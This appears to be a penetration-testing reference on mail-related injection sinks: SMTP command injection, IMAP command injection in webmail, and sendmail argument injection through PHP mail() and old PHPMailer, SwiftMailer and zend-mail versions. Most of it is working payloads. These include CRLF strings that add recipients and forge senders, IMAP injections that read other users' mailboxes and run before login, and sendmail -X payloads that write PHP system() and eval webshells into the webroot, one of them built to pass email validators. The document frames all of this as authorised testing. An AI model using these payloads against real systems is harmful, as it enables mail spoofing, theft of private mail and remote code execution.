# SMTP, IMAP & Mailer-Argument Injection

Three sinks that go beyond building a message: injecting into a **live SMTP
command stream**, into a **webmail→IMAP command stream**, and into the **command-
line arguments of the local MTA** (the PHP `mail()` 5th-param / PHPMailer class
that reaches RCE). These are the high-severity end of the skill. Everything that
sends live mail or writes files is **lab/authorized-only** — use your own
addresses and your own test host. Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## 1. SMTP command injection (web-to-SMTP)

**Where:** an app opens an SMTP session to an MTA and places user input into a
command — typically an address field that becomes `MAIL FROM:<...>` or
`RCPT TO:<...>`, or any value written into the `DATA` block. If CR/LF survives
into that stream, you inject SMTP commands.

**The SMTP conversation you are breaking into:**
```
HELO client
MAIL FROM:<sender>
RCPT TO:<recipient>
DATA
<headers>
<blank line>
<body>
.                      <-- lone dot on its own line ends DATA → message is sent
QUIT
```

### Techniques
**Extra recipient (`RCPT TO`):**
```
email=a@a.test%0d%0aRCPT TO:<‹you›@oast.site>
```
**Override envelope sender (`MAIL FROM`):**
```
email=a@a.test%0d%0aMAIL FROM:<security@‹victim-domain›>
```
**Inject a full `DATA` block (author the whole message):**
```
email=a@a.test%0d%0aDATA%0d%0aSubject:Spoofed%0d%0aFrom:boss@‹victim-domain›%0d%0a%0d%0abody line%0d%0a.%0d%0a
```
**OWASP three-part forged transaction** (end expected → inject → resume so the
app's own command stays valid):
```
email=a@a.test%0d%0aMAIL FROM:<x@ext.test>%0d%0aRCPT TO:<‹you›@oast.site>%0d%0aDATA%0d%0aSubject:x%0d%0a%0d%0ax%0d%0a.%0d%0a
```
**`RSET` then a clean transaction:**
```
email=a@a.test%0d%0aRSET%0d%0aMAIL FROM:<‹you›@oast.site>
```

⚑ **Terminators matter.** The lone `.` on its own line (`%0d%0a.%0d%0a`) is what
makes the MTA accept and send your injected `DATA`. Without it the message sits
unterminated and nothing goes out. On servers advertising `CHUNKING`, `BDAT <n>`
delivers by byte count and sidesteps the dot logic.

**Detect success:** watch the SMTP server's reply codes surfaced in the app
response/logs (`250` accepted, `550`/`553` rejected recipient/sender, `503` bad
sequence) **and** a message delivered to your injected `RCPT TO`. If the MTA
relays your injected recipient to an *external* domain, you also have relay abuse
— demonstrate only with your own external OAST address.

---

## 2. IMAP command injection (webmail)

**Where:** a webmail front-end builds IMAP commands from request parameters —
`mailbox`, message `uid`/`passed_id`, search/sort strings, folder operations, and
(pre-auth) `LOGIN` credentials. CR/LF into any of these injects IMAP commands.
CAPEC-183: usually the attacker is an authenticated webmail user (`H7` is the
pre-auth exception).

**The command you break into** (IMAP commands are tag-prefixed, e.g. `A1`):
```
A1 SELECT "INBOX"
```
Your input lands inside the quoted mailbox → close the quote, add tagged
commands, re-open so the original parses.

### Techniques (full list in `03` §H)
**Canonical `mailbox` injection (OWASP) ★:**
```
read_body.php?mailbox=INBOX%22%0d%0aV1 CAPABILITY%0d%0aV2 SELECT %22INBOX&passed_id=1&startMessage=1
```
Three parts: `INBOX"` (end expected) · `V1 CAPABILITY` (injected) ·
`V2 SELECT "INBOX` (restart expected).

**Read another mailbox / other users' mail:**
```
mailbox=INBOX%22%0d%0aV1 SELECT %22user.victim.Sent
mailbox=INBOX%22%0d%0aV1 FETCH 1:* (BODY[])%0d%0aV2 SELECT %22INBOX
```
**Enumerate mailboxes:**
```
mailbox=INBOX%22%0d%0aV1 LIST %22%22 *%0d%0aV2 SELECT %22INBOX
```
**State change (create/delete/append/store):**
```
mailbox=INBOX%22%0d%0aV1 CREATE %22zqxj%0d%0aV2 SELECT %22INBOX
```
**Pre-auth via `LOGIN` params ★** — inject into `user`/`pass` on the login form so
commands run before/around authentication:
```
user=%22%0d%0aV1 CAPABILITY%0d%0aV2 LOGIN %22x   pass=%22x%22
```

**Detect success:** the IMAP server's **tagged/untagged response** echoed into an
error or debug message — `* CAPABILITY IMAP4rev1 ...`, `V1 OK`, `V1 BAD`,
`* LIST (...) "." "INBOX"`. An unexpected `OK`/data for your injected tag = the
command executed.

⚑ IMAP string literals: besides quoted strings, IMAP supports `{n}` **literal**
syntax (`{5}\r\nhello`) — if quotes are filtered, a literal length prefix can
carry raw bytes including your CRLF.

---

## 3. PHP `mail()` 5th-parameter / sendmail argument injection → file write / RCE

This is the top rung. It is **not** header injection — it's **argument injection**
into the `sendmail` command line (CWE-88).

### The mechanism
```php
mail($to, $subject, $msg, $headers, $additional_params);
```
PHP builds a shell command like `sendmail -t -i <additional_params>` and runs it
through **`escapeshellcmd()`**. Critically:
- `escapeshellcmd()` neutralizes shell metacharacters (`;`, `|`, `` ` ``, `$`, …)
  — so you **cannot** inject a new *shell* command.
- It does **not** stop you adding more **sendmail flags**. If user input reaches
  `$additional_params` (commonly `"-f".$from`), you can append options.
  [Sonar: *Why mail() is dangerous in PHP*](https://www.sonarsource.com/blog/why-mail-is-dangerous-in-php/)

### The dangerous sendmail flags
| Flag | Effect | Abuse |
|------|--------|-------|
| `-X ‹file›` ★ | log the entire SMTP session to `‹file›` | write the message (incl. PHP) to the **webroot** → webshell |
| `-C ‹file›` | use an alternate config file | point at attacker-reachable config; file read |
| `-O ‹opt›=‹val›` | set a sendmail option | `-OQueueDirectory=/tmp` makes `-X` reliable |
| `-f ‹addr›` | set envelope sender | the legitimate use that is the usual entry point |

### The RCE primitive
`-X` writes everything sendmail sees — including the message body — to a file you
name. Put PHP in the body and aim `-X` at a web-served path:
```
‹from›  =  example@example.com -OQueueDirectory=/tmp -X/var/www/html/rce.php
‹body›  =  <?php system($_GET['c']); ?>
→ browse  https://‹target›/rce.php?c=id
```
(Sonar PoC.) Historic CVEs for this exact class: **CVE-2006-1014** (argument
injection via `additional_parameters` / `mb_send_mail`) and **CVE-2006-1015**
(read/write files via sendmail `-C`/`-X`).
[NVD CVE-2006-1014](https://nvd.nist.gov/vuln/detail/CVE-2006-1014) ·
[NVD CVE-2006-1015](https://nvd.nist.gov/vuln/detail/CVE-2006-1015)

### Beating the "we validate the email" defense ★
`FILTER_VALIDATE_EMAIL` and regexes accept **quoted local parts**, allowing
spaces/backslashes/escapes — enough to smuggle flags into the argv. Sonar's
validator-passing payload:
```
'a."'\ -OQueueDirectory=\%0D<?=eval($_GET[c])?>\ -X/var/www/html/"@a.php
```
Treat this as **lab-only**; it writes a PHP eval shell.

⚑ **Preconditions (why it's rarer now):** a real `sendmail`-compatible binary
must be the configured `sendmail_path`; the `-X` target path must be writable and
known (webroot); PHP's internal `mail()` does escape shell metacharacters. On
hosts using an SMTP `mail()` backend (not the binary) or a hardened mailer, this
doesn't apply — but custom `popen("sendmail ...")` code and the vulnerable mailer
libraries below re-open it.

---

## 4. Mailer-library CVEs (the "PwnScriptum" trio, Dawid Golunski, 2016)

Three popular libraries passed a user-controlled address into `mail()`'s 5th
argument when using the local `sendmail` transport — same `-X` → webshell outcome.

**▸ PHPMailer — CVE-2016-10033 / CVE-2016-10045 ★.** `< 5.2.18`: the `Sender`
property (envelope from) reached the `mail()` params; a crafted address injected
`-X`. The 5.2.18 fix (apply `escapeshellarg()`) was **incomplete**, bypassed as
**CVE-2016-10045**; fully fixed in **5.2.20/5.2.21**. CWE-88; in CISA KEV.
Representative payload (exact string is version-specific):
```
Sender = "attacker\" -oQ/tmp/ -X/var/www/html/phpcode.php  x"@‹host›
```
[PHPMailer wiki](https://github.com/PHPMailer/PHPMailer/wiki/About-the-CVE-2016-10033-and-CVE-2016-10045-vulnerabilities) ·
[NVD CVE-2016-10033](https://nvd.nist.gov/vuln/detail/CVE-2016-10033) ·
[opsxcq PoC](https://github.com/opsxcq/exploit-CVE-2016-10033)

**▸ SwiftMailer — CVE-2016-10074.** `<= 5.4.5-DEV`, `Swift_Transport_MailTransport`
(sendmail/`mail()`): a crafted `From`, `Return-Path`, or `Sender` injects
parameters into `mail()`. Same webshell path.
[NVD CVE-2016-10074](https://nvd.nist.gov/vuln/detail/CVE-2016-10074)

**▸ zend-mail — CVE-2016-10034.** Zend Framework / `zend-mail` `Sendmail`
transport: a malicious address injects arbitrary parameters into the system
sendmail program.
[SecurityAffairs](https://securityaffairs.com/55002/hacking/swiftmailer-phpmailer-zendmail-rce.html) ·
[The Hacker News](https://thehackernews.com/2017/01/phpmailer-swiftmailer-zendmail.html)

⚑ All three were re-mediated by **rejecting dangerous characters in addresses**,
because `escapeshellarg`/`escapeshellcmd` were judged insufficient — the lesson
for `04` §7's "it passed the validator" bypasses. If you find any of these
versions bundled (WordPress/Drupal/Joomla plugins often pin old copies),
fingerprint and test the sendmail transport specifically.

---

## 5. Severity framing for these sinks

- **SMTP command injection** → arbitrary mail / spoofing / relay abuse — High.
- **IMAP command injection** → read/alter other mailboxes, pre-auth bypass —
  High/Critical depending on reach and whether it's pre-auth.
- **Mailer argument injection → file write/RCE** → Critical (unauthenticated RCE
  in the PHPMailer case). This is the rung to prove when the preconditions hold.

Report mechanics, the exact sink, the delivered message / server reply / written
file, and the **highest demonstrated** rung — details in `06`.
